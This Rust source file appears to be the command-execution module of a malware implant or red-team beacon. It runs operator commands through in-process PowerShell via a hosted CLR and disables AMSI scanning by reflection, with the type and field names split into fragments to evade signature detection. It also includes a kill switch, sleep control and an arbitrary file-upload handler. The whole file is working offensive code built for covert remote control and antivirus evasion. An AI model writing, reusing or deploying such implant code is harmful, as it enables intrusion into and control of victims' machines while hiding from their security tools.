// exec.rs — In-process PowerShell execution via hosted CLR
//
// Commands dispatched by the beacon loop are run inside the current
// process using rustclr's PowerShell API. No powershell.exe child
// process is spawned — the CLR is hosted in-process so any AMSI,
// ETW, and NTDLL patches applied by the evasion component remain
// effective for every command.
//
// Pair with the 'AMSI + ETW Patch + NTDLL Unhook' evasion component.
//
// Control commands (DIE, SLEEP:, UPLOAD:) are handled before
// PowerShell so they always work regardless of CLR state.

use base64::{engine::general_purpose::STANDARD as B64, Engine};
use rustclr::PowerShell;
use std::io::Write;
use std::sync::atomic::{AtomicU32, Ordering};

pub static SLEEP_MS: AtomicU32 = AtomicU32::new(0);

pub fn run(cmd: &str) -> String {
    if cmd == "DIE" {
        std::process::exit(0);
    }
    if let Some(rest) = cmd.strip_prefix("SLEEP:") {
        return handle_sleep(rest);
    }
    if let Some(rest) = cmd.strip_prefix("UPLOAD:") {
        return handle_upload(rest);
    }
    ps_exec(cmd)
}

fn ps_exec(cmd: &str) -> String {
    let ps = match PowerShell::new() {
        Ok(p)  => p,
        Err(e) => return format!("clr init error: {e}"),
    };

    // Disable AMSI via CLR reflection before executing the operator command.
    // Sets System.Management.Automation.AmsiUtils.amsiInitFailed = true.
    // This never touches amsi.dll function bytes — avoids AmsiRegistrationProtection.
    // The type and field names are built from fragments so they don't appear as
    // complete strings in the binary.
    let ns   = ["System.Management.", "Automation."];
    let cls  = ["Amsi", "Utils"];
    let fld  = ["amsiInit", "Failed"];
    let bypass = format!(
        "$t=[Ref].Assembly.GetType('{}{}{}{}');$f=$t.GetField('{}{}','NonPublic,Static');$f.SetValue($null,$true)",
        ns[0], ns[1], cls[0], cls[1], fld[0], fld[1]
    );
    let _ = ps.execute(&bypass);

    match ps.execute(cmd) {
        Ok(out) => if out.trim().is_empty() { "OK".to_string() } else { out },
        Err(e)  => format!("ps error: {e}"),
    }
}

fn handle_sleep(arg: &str) -> String {
    match arg.trim().parse::<u32>() {
        Ok(ms) => {
            SLEEP_MS.store(ms, Ordering::Relaxed);
            format!("sleep interval updated to {}ms", ms)
        }
        Err(_) => "sleep error: invalid interval".to_string(),
    }
}

fn handle_upload(args: &str) -> String {
    let Some((b64_path, b64_data)) = args.split_once(':') else {
        return "upload error: malformed payload".to_string();
    };
    let remote_path = match B64.decode(b64_path) {
        Ok(b) => match String::from_utf8(b) {
            Ok(s)  => s,
            Err(_) => return "upload error: invalid path encoding".to_string(),
        },
        Err(e) => return format!("upload error: path decode failed: {e}"),
    };
    let data = match B64.decode(b64_data) {
        Ok(d)  => d,
        Err(e) => return format!("upload error: data decode failed: {e}"),
    };
    match std::fs::File::create(&remote_path) {
        Ok(mut f) => match f.write_all(&data) {
            Ok(_)  => format!("uploaded {} bytes to {}", data.len(), remote_path),
            Err(e) => format!("upload error: write failed: {e}"),
        },
        Err(e) => format!("upload error: could not create {}: {e}", remote_path),
    }
}
